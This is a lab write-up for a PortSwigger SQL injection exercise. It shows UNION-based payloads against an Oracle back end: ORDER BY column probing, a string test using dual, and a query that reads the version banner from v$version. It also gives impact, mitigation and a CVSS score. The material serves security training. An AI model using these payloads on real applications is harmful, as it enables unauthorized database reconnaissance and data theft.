# Title: SQL Injection UNION Attack to Query Database Version on Oracle

**Lab URL:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle

## Description

The application is vulnerable to SQL Injection in the product category filter parameter. The back-end database is Oracle. An attacker can exploit this vulnerability using a UNION-based attack to extract the database version string from the `v$version` system view. Oracle databases require a `FROM` clause in every `SELECT` statement, necessitating the use of the built-in `dual` table.

## Steps to Exploit

1. Navigate to the product listing page and select any category.
2. Intercept the request in Burp Suite.
3. Determine the number of columns in the original query using `ORDER BY`:
   ```
   ' ORDER BY 1--
   ' ORDER BY 2--
   ' ORDER BY 3--  → Error (only 2 columns)
   ```
4. Confirm both columns accept string data:
   ```
   ' UNION SELECT 'a','a' FROM dual--
   ```
5. Retrieve the database version:
   ```
   ' UNION SELECT banner, NULL FROM v$version--
   ```
6. Observe the Oracle version string in the response.

## Proof of Concept

**Payload to determine column count:**

```
' ORDER BY 2--
```

**Payload to retrieve Oracle version:**

```
' UNION SELECT banner, NULL FROM v$version--
```

The response displays the Oracle database version banner (e.g., `Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production`).

## Impact

- Disclosure of database type and exact version information.
- Facilitates further targeted SQL injection attacks.
- Version disclosure aids in identifying known CVEs and exploits.
- Entry point for full database enumeration (tables, columns, data).

## Mitigation / Remediation

1. Use parameterized queries (prepared statements) for all database interactions.
2. Implement strict server-side input validation.
3. Suppress detailed error messages and database version information in responses.
4. Apply the principle of least privilege to database accounts.

## CVSS Score

**CVSS v3.1 Score: 5.3 (Medium)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`

### CVSS Justification

| Metric | Value | Rationale |
|---|---|---|
| Attack Vector | Network | Exploitable remotely through the category filter |
| Attack Complexity | Low | No special conditions required |
| Privileges Required | None | No authentication needed |
| User Interaction | None | No user action required |
| Scope | Unchanged | Impact remains within the application |
| Confidentiality Impact | Low | Database version information disclosed |
| Integrity Impact | None | No data modification in this exploit |
| Availability Impact | None | No service disruption |
